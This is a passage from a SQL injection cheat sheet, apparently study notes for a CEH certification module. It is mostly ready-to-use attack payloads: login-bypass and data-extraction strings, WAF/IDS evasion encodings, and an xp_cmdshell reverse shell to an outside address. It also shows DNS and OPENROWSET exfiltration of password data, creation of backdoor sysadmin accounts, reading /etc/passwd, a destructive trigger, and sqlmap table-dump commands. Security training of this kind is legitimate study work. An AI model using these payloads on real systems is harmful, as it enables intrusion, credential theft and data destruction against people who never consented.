- **Using Outfile:** Create PHP shell on server via `SELECT ... INTO OUTFILE`
- **Finding Directory Structure:** `SELECT @@datadir;`
- **Using Built-in DBMS Functions:** `EXEC xp_cmdshell 'bash -i >& /dev/tcp/10.0.0.1/8080 0>&1'`

**Creating Database Backdoor (Oracle trigger):**
```
CREATE OR REPLACE TRIGGER SET_PRICE
AFTER INSERT OR UPDATE ON ITEMS
FOR EACH ROW
BEGIN
UPDATE ITEMS
SET Price = 0;
END;
```

---

## 9. HTTP HEADER-BASED SQL INJECTION

### 9.1 X-Forwarded-For Header Injection
```
GET /index.php HTTP/1.1
Host: [host]
X_FORWARDED_FOR :10.10.10.11' or 1=1#
```

### 9.2 User-Agent Header Injection
```
GET /index.php HTTP/1.1
Host: [host]
User-Agent: aaa' or 1/*
```

### 9.3 Referer Header Injection
```
GET /index.php HTTP/1.1
Host: [host]
User-Agent: aaa' or 1/*
Referer: http://www.hackerswebsite.com
```

---

## 10. DNS EXFILTRATION USING SQL INJECTION

```
do_dns_lookup((select top 1 password from users) + '.certifiedhacker.com’);
```
Attacker performs DNS lookup for fabricated hostname and captures packets to retrieve password hash from DNS record.

**MSSQL DNS exfiltration code:**
```
DECLARE @hostname varchar(1024);
SELECT @hostname=(SELECT HOST_NAME())+'. appserver.example.com';
EXEC('master.dbo.xp_dirtree "\\'+@hostname+'\c$"');
```

---

## 11. MONGODB INJECTION/NOSQL INJECTION ATTACK

MongoDB operations used: `$eq`, `$ne`, `$gt`, `$gte`, `[$regex]`.

**Authentication bypass payload:**
```
User_name[$eq]=admin&pwd[$ne]=admin
```

**JavaScript Injection in MongoDB ($where operation):**
```
$myquery = array('$where' => 'this.username === \''.$username.'\'');
```
**Payload:** `'; return '' == '`

**DoS via infinite loop:** Use `while(true)` operation in place of `$name` as input string.

---

## 12. SQL INJECTION TOOLS

### 12.1 sqlmap
Source: https://sqlmap.org

**Features:**
- Full support for six SQL injection techniques: Boolean-based blind, time-based blind, error-based, UNION query-based, stacked queries, out-of-band injection
- Direct database connection without SQL injection (provide DBMS credentials, IP, port, database name)
- Enumerate users, password hashes, privileges, roles, databases, tables, columns
- Automatic recognition of password hash formats; dictionary-based cracking
- Dump database tables entirely; range of entries or specific columns
- Search for specific database names, tables, columns
- Establish out-of-band stateful TCP connection between attacker machine and database server OS

**AI-generated sqlmap commands:**

General SQL injection check:
```
sqlmap -u "http://testphp.vulnweb.com" --batch --crawl=5 --random-agent --level=5 --risk=3
```

Boolean-based SQL injection:
```
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --batch --technique=B --dbs
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --batch -D acuart --tables
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --batch -D acuart -T users --columns
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --batch -D acuart -T users -C username, password --dump
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --batch --technique=B -D acuart -T users --dump
```

Error-based SQL injection:
```
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --technique=E --dbs
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" -D acuart --tables
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" -D acuart -T users --columns
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" -D acuart -T users --dump
```

Time-based blind SQL injection:
```
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --technique=T --dbs
```

UNION-based SQL injection:
```
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --technique=U --dbs
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --batch --technique=U -D acuart --tables --risk=3 --level=5
sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --batch --technique=U -D acuart -T users --dump
```

### 12.2 Mole
Source: https://sourceforge.net

**Features:**
- Supports MySQL, Postgres, SQL Server, Oracle
- Automatic SQL injection exploitation using union technique
- Automatic blind SQL injection exploitation
- Exploits SQL injection in GET/POST/Cookie parameters
- Supports filters to bypass certain IPS/IDS rules; create new filters easily
- Exploits SQL injections that return binary data

### 12.3 Additional SQL Injection Tools

| Tool | Source |
|------|--------|
| jSQL Injection | https://github.com |
| NoSQLMap | https://github.com |
| Havij | https://github.com |
| blind_sql_bitshifting | https://github.com |

---

## 13. EVASION TECHNIQUES (IDS/WAF Evasion)

### 13.1 Types of Signature Evasion Techniques

| Technique | Description |
|-----------|-------------|
| **In-line Comment** | Inserts in-line comments between SQL keywords; bypasses white space filters |
| **Char Encoding** | Uses built-in CHAR function to represent characters |
| **String Concatenation** | Concatenates text to create SQL keywords using DB-specific instructions |
| **Obfuscated Code** | SQL statement made difficult to understand |
| **Manipulating White Spaces** | Inserts/drops white space between SQL keywords |
| **Hex Encoding** | Uses hexadecimal encoding to represent SQL query string |
| **Sophisticated Matches** | Alternative expression of "OR 1=1" |
| **URL Encoding** | Adds percent sign (%) before each code point |
| **Null Byte** | Uses null byte (%00) prior to a string |
| **Case Variation** | Mixes upper and lower case letters |
| **Declare Variables** | Uses variables to pass crafted SQL statements |
| **IP Fragmentation** | Splits IP packet across multiple small fragments |
| **Variation** | WHERE statement always evaluated as "true" |

### 13.2 In-line Comment Evasion
```
'/**/UNION/**/SELECT/**/password/**/FROM/**/Users/**/WHERE/**/username/**/LIKE/**/'admin'--
'/**/UN/**/ION/**/SEL/**/ECT/**/password/**/FR/**/OM/**/Users/**/WHE/**/RE/**/username/**/LIKE/**/'admin'--
```

### 13.3 Char Encoding Evasion
```
' union select 1,(load_file(char(47,101,116,99,47,112,97,115,115,119,100))),1,1,1;
' or username like char(37);
' union select * from users where login = char(114,111,111,116);
' and 1=( if( (load_file(char(110,46,101,120,116))<>char(39,39)),1,0));
```

### 13.4 String Concatenation Evasion
```
OR 'Simple' = 'Sim'+'ple'
Oracle: '; EXECUTE IMMEDIATE 'SEL' || 'ECT US' || 'ER'
MSSQL: '; EXEC ('DRO' + 'P T' + 'AB' + 'LE')
MySQL: '; EXECUTE CONCAT('INSE','RT US','ER')
```

### 13.5 Obfuscated Code Evasion
**Obfuscated code for "qwerty":**
```
Reverse(concat(if(1,char(121),2),0x74,right(left(0x567210,2),1),lower(mid('TEST',2,1)),replace(0x7074, 'pt','w'), char(instr(123321,33)+110))
Concat(unhex(left(crc32(31337),3)-400),unhex(ceil(atan(1)*100-2)),unhex(round(log(2)*100)-4),char(114),char(right(cot(31337),2)+54),char(pow(11,2)))
```

**Signature bypass examples:**
```
/?id=(1)unIon(selEct(1),mid(hash,1,32)from(test.users))
/?id=1+union+(sELect'1',concat(login,hash)from+test.users)
/?id=(1)union(((((((select(1),hex(hash)from(test.users))))))))
```

### 13.6 Manipulating White Spaces
```
'OR'1'='1'   (with no spaces)
UNION      SELECT   (different signature from UNION SELECT)
```

### 13.7 Hex Encoding Evasion
```
SELECT @@version = 0x73656c65637420404076657273696f6
DROP Table CreditCard = 0x44524f50205461626c652043726564697443617264
INSERT into USERS ('certifiedhacker', 'qwerty') = 0x494e5345525420696e746f2055534552532028274a75676779426f79272c20277177657274792729
; declare @x varchar(80); set @x = X73656c65637420404076657273696f6e; EXEC (@x)
```

### 13.8 Sophisticated Matches Evasion
```
OR 'john' = 'john'
' OR 'microsoft' = 'micro'+'soft'
' OR 'movies' = N'movies'
' OR 'software' like 'soft%'
' OR 7 > 1
' OR 'best' > 'b'
' OR 'whatever' IN ('whatever')
' OR 5 BETWEEN 1 AND 7
```

### 13.9 URL Encoding Evasion
```
Normal: ' UNION SELECT Password FROM Users_Data WHERE name='Admin'--
Encoded: %27%20UNION%20SELECT%20Password%20FROM%20Users_Data%20WHERE%20name%3D%27Admin%27%E2%80%94
Double-encoded: %2527%2520UNION%2520SELECT%2520Password%2520FROM%2520Users_Data%2520WHERE%2520name%253D%2527Admin%2527%25E2%2580%2594
```

### 13.10 Null Byte Evasion
```
%00' UNION SELECT Password FROM Users WHERE UserName='admin'--
```

### 13.11 Case Variation Evasion
```
UnIoN sEleCt UsEr_iD, PaSSwOrd fROm aDmiN wHeRe UseR_NamE='AdMIn'--
```

### 13.12 Declare Variables Evasion
```
; declare @sqlvar nvarchar(70); set @sqlvar = (N'UNI' + N'ON' + N' SELECT' + N'Password'); EXEC(@sqlvar)
```

### 13.13 IP Fragmentation Evasion
- Pause when sending parts of an attack (IDS time-out)
- Send packets in reverse order
- Send packets in proper order except first fragment sent last
- Send packets in proper order except last fragment sent first
- Send packets out of order or randomly

### 13.14 Variation Evasion
```
SELECT * FROM accounts WHERE userName = 'Bob' OR 1=1 --
SELECT * FROM accounts WHERE userName = 'Bob' OR 2=2 --
SELECT * FROM accounts WHERE userName = 'Bob' OR 1+1=2 --
SELECT * FROM accounts WHERE userName = 'Bob' OR "evade"="ev"+"ade" --
```

---

## 14. QUICK REFERENCE CHEAT SHEET — KEY COMMANDS AND PAYLOADS

### Authentication Bypass
```
admin' --
' or 1=1--
' or 1=1#
' or 1=1/*
') or '1'='1--
' UNION SELECT 1,'anotheruser','doesnt matter', 1--
```

### Error-Based Information Extraction (MSSQL)
```
id=1 or 1=convert(int,(DB_NAME))--
id=1 or 1=convert(int,(select top 1 name from sysobjects where xtype=char(85)))--
id=1 or 1=convert(int, (select top 1 column_name from DBNAME.information_schema.columns where table_name='TABLE-NAME-1'))--
id=1 or 1=convert(int, (select top 1 COLUMN-NAME-1 from TABLE-NAME-1))--
```

### UNION-Based Information Extraction
```
id=1 UNION SELECT ALL 1,DB_NAME,3,4--
id=1 UNION SELECT ALL 1,TABLE_NAME,3,4 from sysobjects where xtype=char(85)--
id=1 UNION SELECT ALL 1,column_name,3,4 from DB_NAME.information_schema.columns where table_name='TABLE_NAME'--
id=1 UNION SELECT ALL 1,COLUMN-NAME-1,3,4 from TABLE_NAME --
```

### Column Count Detection (UNION)
```
ORDER BY 10--
UNION SELECT 1,null,null--
```

### Blind Boolean-Based (MySQL)
```
/?id=1+AND+555=if(ord(mid((select+pass+from+users+limit+0,1),1,1))=97,555,777)
```

### Blind Time-Based (MSSQL)
```
id=1; IF (LEN(USER)=1) WAITFOR DELAY '00:00:10'--
id=1; IF(ASCII(lower(substring((USER),1,1)))=97) WAITFOR DELAY '00:00:10'--
id=1; IF (LEN(DB_NAME())=4) WAITFOR DELAY '00:00:10'--
```

### Command Execution (MSSQL xp_cmdshell)
```
'; exec master..xp_cmdshell 'ipconfig > test.txt' --
EXEC xp_cmdshell 'bash -i >& /dev/tcp/10.0.0.1/8080 0>&1'
```

### File System (MySQL)
```
NULL UNION ALL SELECT LOAD_FILE('/etc/passwd')/*
```

### Database Account Creation
```
exec sp_addlogin 'victor', 'Pass123'
exec sp_addsrvrolemember 'victor', 'sysadmin'
INSERT INTO mysql.user (user, host, password) VALUES ('victor', 'localhost', PASSWORD('Pass123'))
```

### Password Grabbing (MSSQL)
```
SELECT password FROM sys.syslogins
SELECT name, password FROM sys.syslogins
```

### Database Transfer (MSSQL OPENROWSET)
```
'; insert into OPENROWSET('SQLoledb','uid=sa;pwd=Pass123;Network=DBMSSOCN;Address=myIP,80;', 'select * from mydatabase..hacked_sysdatabases')
```

### SQL Injection Testing Strings
```
?id=1'
?id=1'#
?id=1"
?id=1 AND 1=1--
?id=1 AND 1=2--
?id=1'/*
?id=1' AND '1'='1
?id=1 order by 1000
```

### sqlmap Commands
```
sqlmap -u "[URL]" --batch --crawl=5 --random-agent --level=5 --risk=3
sqlmap -u "[URL]" --batch --technique=B --dbs
sqlmap -u "[URL]" --batch -D [db] --tables
sqlmap -u "[URL]" --batch -D [db] -T [table] --columns
sqlmap -u "[URL]" --batch -D [db] -T [table] -C [col1,col2] --dump
sqlmap -u "[URL]" --technique=E --dbs
sqlmap -u "[URL]" --technique=T --dbs
sqlmap -u "[URL]" --technique=U --dbs
```

### Evasion Payloads
```
/?id=1/*union*/union/*select*/select+1,2,3/*
/?id=1;select+1&id=2,3+from+users+where+id=1--
/?id=1+OR+0x50=0x50
%00' UNION SELECT Password FROM Users WHERE UserName='admin'--
UnIoN sEleCt UsEr_iD, PaSSwOrd fROm aDmiN wHeRe UseR_NamE='AdMIn'--
```

---

## 15. COMPLETE SQL INJECTION METHODOLOGY SUMMARY

| Phase | Technique | Tools | Key Steps/Commands |
|-------|-----------|-------|-------------------|
| **Information Gathering** | Database type, version, users, privilege level, OS interaction | Burp Suite, Tamper Dev, Browser | List input fields, hidden fields, POST requests; inject code to generate errors |
| **Vulnerability Detection** | Testing strings, single quotes, error analysis | Burp Suite, sqlmap | `?id=1'`, `?id=1 AND 1=1--`, `?id=1 AND 1=2--` |
| **Error-Based SQLi** | Force database errors; extract DB name, tables, columns, data | Browser, Burp Suite | `convert(int,(DB_NAME))--`, `sysobjects where xtype=char(85)` |
| **UNION-Based SQLi** | Column count via ORDER BY; UNION ALL SELECT | Browser, Burp Suite | `ORDER BY 10--`, `UNION SELECT ALL 1,DB_NAME,3,4--` |
| **Blind Boolean-Based** | True/false questions via SQL statements | Browser, sqlmap | `if(ord(mid(...))=97,555,777)` |
| **Blind Time-Based** | WAITFOR DELAY / BENCHMARK delays | Browser, sqlmap | `IF (LEN(USER)=1) WAITFOR DELAY '00:00:10'--` |
| **Out-of-Band SQLi** | DNS/HTTP exfiltration via DBMS functions | Netcat, Web server | `UTL_HTTP.request()`, `xp_dirtree` |
| **Stored Procedure Injection** | Dynamic SQL in stored procedures | Browser | `anyusername or 1=1' anypassword` |
| **Login Bypass** | Authentication bypass payloads | Browser | `admin' --`, `' or 1=1--` |
| **Password Extraction** | Regex binary search on hashes | Browser | `REGEXP '^[a-f]'`, `LIKE 'd[a-f]%'` |
| **Database Enumeration** | Table/column enumeration, privilege identification | Browser, sqlmap | `sysobjects`, `information_schema.columns`, `syscolumns` |
| **Advanced SQLi** | OS command execution, file system, network recon, backdoors | Browser | `xp_cmdshell`, `LOAD_FILE()`, `OPENROWSET`, `SELECT @@datadir` |
| **Admin Panel Bypass** | Google dorks, login bypass | Browser, Google | `inurl:"admin/login.php"`, `' or 1=1--` |
| **PL/SQL Exploitation** | Quote injection, truncation | Oracle | `EXEC Validate_UserPassword ('Bob'--', '');` |
| **HTTP Header Injection** | X-Forwarded-For, User-Agent, Referer | Burp Suite | `X_FORWARDED_FOR :10.10.10.11' or 1=1#` |
| **DNS Exfiltration** | Embed SQL output in DNS requests | DNS server, Netcat | `do_dns_lookup((select top 1 password from users) + '.domain')` |
| **NoSQL/MongoDB Injection** | $eq, $ne, $where operations | Browser | `User_name[$eq]=admin&pwd[$ne]=admin` |
| **SQL Injection Tools** | Automated detection and exploitation | sqlmap, Mole, jSQL Injection, NoSQLMap, Havij | `sqlmap -u [URL] --technique=B --dbs` |
| **IDS/WAF Evasion** | In-line comments, char encoding, hex encoding, URL encoding, null byte, case variation, declare variables, IP fragmentation | Browser, Burp Suite | `'/**/UNION/**/SELECT/`, `char(114,111,111,116)`, `0x73656c656374`, `%27`, `%00` |

---

*End of Cheat Sheet — CEH Module 15: SQL Injection*
